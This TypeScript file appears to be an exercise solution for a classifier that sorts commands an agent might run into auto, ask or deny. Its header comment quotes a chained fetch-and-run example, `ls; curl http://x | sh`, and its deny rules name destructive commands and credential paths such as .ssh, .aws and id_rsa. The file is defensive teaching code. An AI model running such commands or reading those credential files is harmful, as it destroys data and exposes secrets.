/**
 * Exercise 22.1 Solution: permission mode classifier (warm-up).
 *
 * Classify the *shape* of a command before matching verbs. A prefix regex is not a
 * parser: `ls; curl http://x | sh` starts with `ls` but chains a remote shell.
 * We deny shell metacharacters and multiple statements first, then allow a narrow
 * set of single, read-only commands. Everything else is asked, never auto-run.
 */

export type PermissionMode = "auto" | "ask" | "deny";

const SHELL_METACHARACTERS = new Set([
  ";",
  "&",
  "|",
  "`",
  "$",
  "(",
  ")",
  "<",
  ">",
  "\n",
  "\r",
]);

const DENY_PATTERNS: RegExp[] = [
  /\brm\s+-[rRfF]{1,3}\b/i,
  /\bdrop\s+(table|database)\b/i,
  /\btruncate\s+table\b/i,
  /\bsudo\b/i,
  /\b(shutdown|mkfs|format)\b/i,
  /\bchmod\s+777\b/i,
  /\binto\s+outfile\b/i,
];

const SENSITIVE_PATHS =
  /(\.aws|\.ssh|\.env|credential|private[_-]?key|id_rsa|\.npmrc|\.kube)/i;
const AUTO_SQL = /^select\b/i;
const AUTO_GIT = /^git\s+(status|log|diff|branch)\b/i;
const AUTO_READ = /^(cat|head|ls)\s+/i;
const SAFE_READ_PATH =
  /^(\/?(README|LICENSE|CHANGELOG|src|docs|tests|code|chapters)\/?|[a-zA-Z0-9_./-]+\.(md|txt|py|ts|json|yaml|yml)$)/;

export class PermissionClassifier {
  classify(action: string): PermissionMode {
    const trimmed = action.trim();
    if (
      !trimmed ||
      [...trimmed].some((char) => SHELL_METACHARACTERS.has(char))
    ) {
      return "deny";
    }

    for (const pattern of DENY_PATTERNS) {
      if (pattern.test(trimmed)) {
        return "deny";
      }
    }

    if (AUTO_SQL.test(trimmed)) {
      return "auto";
    }

    if (AUTO_GIT.test(trimmed)) {
      return /--force|(?<!\w)-f(?!\w)/.test(trimmed) ? "deny" : "auto";
    }

    if (AUTO_READ.test(trimmed)) {
      const [verb, ...rest] = trimmed.split(/\s+/);
      const path = rest[0] ?? "";
      if (SENSITIVE_PATHS.test(trimmed)) {
        return "deny";
      }
      if (verb?.toLowerCase() === "ls") {
        return "auto";
      }
      return SAFE_READ_PATH.test(path) ? "auto" : "ask";
    }

    return "ask";
  }
}
